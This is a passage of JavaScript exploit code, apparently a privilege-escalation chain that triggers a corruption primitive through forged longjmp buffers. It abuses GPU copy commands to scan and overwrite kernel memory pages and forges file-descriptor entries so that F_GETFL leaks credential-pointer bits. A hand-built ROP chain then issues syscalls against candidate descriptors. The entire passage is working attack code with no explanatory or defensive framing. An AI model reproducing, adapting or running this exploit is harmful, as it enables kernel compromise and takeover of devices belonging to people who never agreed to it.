      p12fdScans[211] = ss;
      if (ss.pays > 0) p12fdPayPages.push(211);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(212), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[212] = ss;
      if (ss.pays > 0) p12fdPayPages.push(212);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(213), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[213] = ss;
      if (ss.pays > 0) p12fdPayPages.push(213);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(214), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[214] = ss;
      if (ss.pays > 0) p12fdPayPages.push(214);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(215), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[215] = ss;
      if (ss.pays > 0) p12fdPayPages.push(215);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(216), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[216] = ss;
      if (ss.pays > 0) p12fdPayPages.push(216);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(217), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[217] = ss;
      if (ss.pays > 0) p12fdPayPages.push(217);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(218), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[218] = ss;
      if (ss.pays > 0) p12fdPayPages.push(218);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(219), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[219] = ss;
      if (ss.pays > 0) p12fdPayPages.push(219);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(220), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[220] = ss;
      if (ss.pays > 0) p12fdPayPages.push(220);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(221), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[221] = ss;
      if (ss.pays > 0) p12fdPayPages.push(221);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(222), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[222] = ss;
      if (ss.pays > 0) p12fdPayPages.push(222);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(223), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[223] = ss;
      if (ss.pays > 0) p12fdPayPages.push(223);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(224), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[224] = ss;
      if (ss.pays > 0) p12fdPayPages.push(224);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(225), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[225] = ss;
      if (ss.pays > 0) p12fdPayPages.push(225);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(226), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[226] = ss;
      if (ss.pays > 0) p12fdPayPages.push(226);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(227), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[227] = ss;
      if (ss.pays > 0) p12fdPayPages.push(227);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(228), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[228] = ss;
      if (ss.pays > 0) p12fdPayPages.push(228);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(229), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[229] = ss;
      if (ss.pays > 0) p12fdPayPages.push(229);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(230), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[230] = ss;
      if (ss.pays > 0) p12fdPayPages.push(230);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(231), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[231] = ss;
      if (ss.pays > 0) p12fdPayPages.push(231);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(232), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[232] = ss;
      if (ss.pays > 0) p12fdPayPages.push(232);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(233), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[233] = ss;
      if (ss.pays > 0) p12fdPayPages.push(233);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(234), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[234] = ss;
      if (ss.pays > 0) p12fdPayPages.push(234);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(235), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[235] = ss;
      if (ss.pays > 0) p12fdPayPages.push(235);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(236), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[236] = ss;
      if (ss.pays > 0) p12fdPayPages.push(236);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(237), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[237] = ss;
      if (ss.pays > 0) p12fdPayPages.push(237);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(238), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[238] = ss;
      if (ss.pays > 0) p12fdPayPages.push(238);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(239), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[239] = ss;
      if (ss.pays > 0) p12fdPayPages.push(239);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(240), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[240] = ss;
      if (ss.pays > 0) p12fdPayPages.push(240);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(241), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[241] = ss;
      if (ss.pays > 0) p12fdPayPages.push(241);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(242), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[242] = ss;
      if (ss.pays > 0) p12fdPayPages.push(242);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(243), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[243] = ss;
      if (ss.pays > 0) p12fdPayPages.push(243);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(244), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[244] = ss;
      if (ss.pays > 0) p12fdPayPages.push(244);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(245), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[245] = ss;
      if (ss.pays > 0) p12fdPayPages.push(245);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(246), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[246] = ss;
      if (ss.pays > 0) p12fdPayPages.push(246);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(247), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[247] = ss;
      if (ss.pays > 0) p12fdPayPages.push(247);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(248), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[248] = ss;
      if (ss.pays > 0) p12fdPayPages.push(248);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(249), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[249] = ss;
      if (ss.pays > 0) p12fdPayPages.push(249);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(250), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[250] = ss;
      if (ss.pays > 0) p12fdPayPages.push(250);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(251), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[251] = ss;
      if (ss.pays > 0) p12fdPayPages.push(251);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(252), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[252] = ss;
      if (ss.pays > 0) p12fdPayPages.push(252);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(253), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[253] = ss;
      if (ss.pays > 0) p12fdPayPages.push(253);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(254), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[254] = ss;
      if (ss.pays > 0) p12fdPayPages.push(254);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(255), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[255] = ss;
      if (ss.pays > 0) p12fdPayPages.push(255);
      probePost('p12fd-scan-progress', 'p=255|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) probePost('p12fd-retry2-scan', 'payPages=' + p12fdPayPages.length);
    p12WaitNs = 100000000;

    const p12fdAll = p12fdScans;
    const p12fdPgSum = p12fdPayPages.length
      ? p12fdPayPages.map((i) => `p${i}=${p12fdAll[i].pays}/${p12fdAll[i].ptrs}/${p12fdAll[i].nz.toString(16)}/${p12fdAll[i].qoff8.toString(16)}`).join(',')
      : `none|pages=${p12fdAll.length}|firstAll=` + p12fdAll.slice(0, 128).map((s, i) => `${i}:${s.pays}/${s.ptrs}/${s.nz.toString(16)}/${s.qoff8.toString(16)}`).join(',');
    const p12fdEntries = p12fdAll.map((s, i) => ({ s, i })).
      filter((x) => x.s.pays > 0 && x.s.sampleOff >= 0 && x.s.sampleQ0 > 0n);
    if (p12fdEntries.length === 0) {
      verdict(`P12FD_ENTRY_MISS|${p12fdPgSum}`, 'fail');
      return;
    }
    const p12fdTestCount = Math.min(p12fdEntries.length, 18);
    // Direct shifted-read setup: point each sample fde_file at realFp-0x14 so
    // F_GETFL reads realFp+0x10 (f_cred low32). f_count word is realFp+0x14
    // (f_cred high32, nonzero heap high bits, never 0xffffffff).
    const p12fdForgeOne = (e) => {
      const dst = p12fdPageVa(e.i) + e.s.sampleOff;
      const val = e.s.sampleQ0 - 0x14n;
      stage_write64(stage_view, p12_src_off, val);
      p12_write_copy_cmd(p12_src_va, dst, 8);
      p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);
      seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    };
    const p12fdProtEntry = (e) => {
      p12_frame(74, p12fdPageVa(e.i), 0x4000, 0x33);
      seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    };
    const p12fdRestorePrepList = (list) => {
      const cmdOff = p12_map_off + 0x2800;
      const cmdVa = stage.backing + cmdOff;
      let n = 0;
      for (const e of list) {
        const valOff = p12_src_off + n * 8;
        stage_write64(stage_view, valOff, e.s.sampleQ0);
        const srcVa = stage.backing + valOff;
        const dstVa = p12fdPageVa(e.i) + e.s.sampleOff;
        const po = cmdOff + n * 28;
        stage_view.setUint32(po + 0, 0xC0055000, true);
        stage_view.setUint32(po + 4, 0x8C00C000, true);
        stage_view.setUint32(po + 8, srcVa % 4294967296, true);
        stage_view.setUint32(po + 12, Math.floor(srcVa / 4294967296), true);
        stage_view.setUint32(po + 16, dstVa % 4294967296, true);
        stage_view.setUint32(po + 20, Math.floor(dstVa / 4294967296), true);
        stage_view.setUint32(po + 24, 8, true);
        n++;
      }
      stage_view.setUint32(p12_ibd_off + 0x00, 0xC0023F00, true);
      stage_view.setUint32(p12_ibd_off + 0x04, cmdVa % 4294967296, true);
      stage_view.setUint32(p12_ibd_off + 0x08, Math.floor(cmdVa / 4294967296), true);
      stage_view.setUint32(p12_ibd_off + 0x0C, 7 * n, true);
      stage_view.setUint32(p12_sub_off + 0x00, 0, true);
      stage_view.setUint32(p12_sub_off + 0x04, 1, true);
      stage_view.setUint32(p12_sub_off + 0x08, p12_ibd_va % 4294967296, true);
      stage_view.setUint32(p12_sub_off + 0x0C, Math.floor(p12_ibd_va / 4294967296), true);
      p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);
      seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    };
    if (p12fdTestCount > 0) { p12fdProtEntry(p12fdEntries[0]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[0]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 1) { p12fdProtEntry(p12fdEntries[1]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[1]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 2) { p12fdProtEntry(p12fdEntries[2]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[2]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 3) { p12fdProtEntry(p12fdEntries[3]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[3]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 4) { p12fdProtEntry(p12fdEntries[4]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[4]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 5) { p12fdProtEntry(p12fdEntries[5]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[5]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 6) { p12fdProtEntry(p12fdEntries[6]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[6]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 7) { p12fdProtEntry(p12fdEntries[7]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[7]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 8) { p12fdProtEntry(p12fdEntries[8]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[8]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 9) { p12fdProtEntry(p12fdEntries[9]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[9]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 10) { p12fdProtEntry(p12fdEntries[10]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[10]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 11) { p12fdProtEntry(p12fdEntries[11]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[11]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 12) { p12fdProtEntry(p12fdEntries[12]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[12]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 13) { p12fdProtEntry(p12fdEntries[13]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[13]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 14) { p12fdProtEntry(p12fdEntries[14]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[14]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 15) { p12fdProtEntry(p12fdEntries[15]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[15]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 16) { p12fdProtEntry(p12fdEntries[16]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[16]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    if (p12fdTestCount > 17) { p12fdProtEntry(p12fdEntries[17]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdForgeOne(p12fdEntries[17]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); }
    const p12fdCands = [];
    for (let ei = 0; ei < p12fdTestCount; ei++) {
      const e = p12fdEntries[ei];
      for (let k = 0; k <= (p12fdPayPages.maxK || 6); k++) {
        const num = k * 0x4000 + e.s.sampleOff - 8;
        if (num >= 0 && num % 0x30 === 0) {
          const fd = Math.floor(num / 0x30);
          if (fd >= 0 && fd <= (p12fdPayPages.maxFd || 0x83c)) p12fdCands.push({ ei, k, fd, res: RESULT_OFF + 0x100 + p12fdCands.length * 8 });
        }
      }
    }
    if (p12fdTestCount === 0 || p12fdCands.length === 0) {
      const p12fdMissList0 = p12fdEntries.slice(0, p12fdTestCount);
      if (p12fdMissList0.length) {
        p12fdRestorePrepList(p12fdMissList0);
        triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
        p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      }
      verdict(`P12FD_FGETFL_MISS|entries=${p12fdEntries.length}|tested=${p12fdTestCount}|cands=0`, 'fail');
      return;
    }
    let p12fdFpos = P12FD_CHAIN;
    const p12fdPushF = (v) => { stage_write64(stage_view, p12fdFpos, v); p12fdFpos += 8; };
    p12fdPushF(targets.pop_rax);
    for (let i = 0; i < p12fdCands.length; i++) {
      if (i > 0) p12fdPushF(targets.pop_rax);
      p12fdPushF(92n);
      p12fdPushF(targets.pop_rdi); p12fdPushF(BigInt(p12fdCands[i].fd));
      p12fdPushF(targets.pop_rsi); p12fdPushF(3n);
      p12fdPushF(trampoline);
      p12fdPushF(targets.pop_rdi); p12fdPushF(stage.backing + p12fdCands[i].res);
      p12fdPushF(targets.store_rax);
    }
    p12fdPushF(targets.pop_rdi); p12fdPushF(stage.backing + JMPBUF_ORIG);
    p12fdPushF(targets.ret); p12fdPushF(targets.longjmp_fn);
    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    let p12fdHit = -1, p12fdHitVal = 0;
    for (let i = 0; i < p12fdCands.length; i++) {
      p12fdCands[i].val = stage_view.getUint32(p12fdCands[i].res, true);
      if (p12fdCands[i].val > p12fdHitVal) { p12fdHitVal = p12fdCands[i].val; p12fdHit = i; }
    }
    const p12fdCandLog = p12fdCands.map((c, i) => `${i}:e${c.ei}k${c.k}fd${c.fd}=${hex32(c.val)}`).join(',');
    probePost('p12fd-fgetfl', `entries=${p12fdEntries.length}|tested=${p12fdTestCount}|hit=${p12fdHit}|hitVal=0x${hex32(p12fdHitVal)}|cands=${p12fdCandLog}`);
    if (p12fdHit < 0 || p12fdHitVal <= 0x10000) {
      const p12fdMissList1 = p12fdEntries.slice(0, p12fdTestCount);
      if (p12fdMissList1.length) {
        p12fdRestorePrepList(p12fdMissList1);
        triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
        p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      }
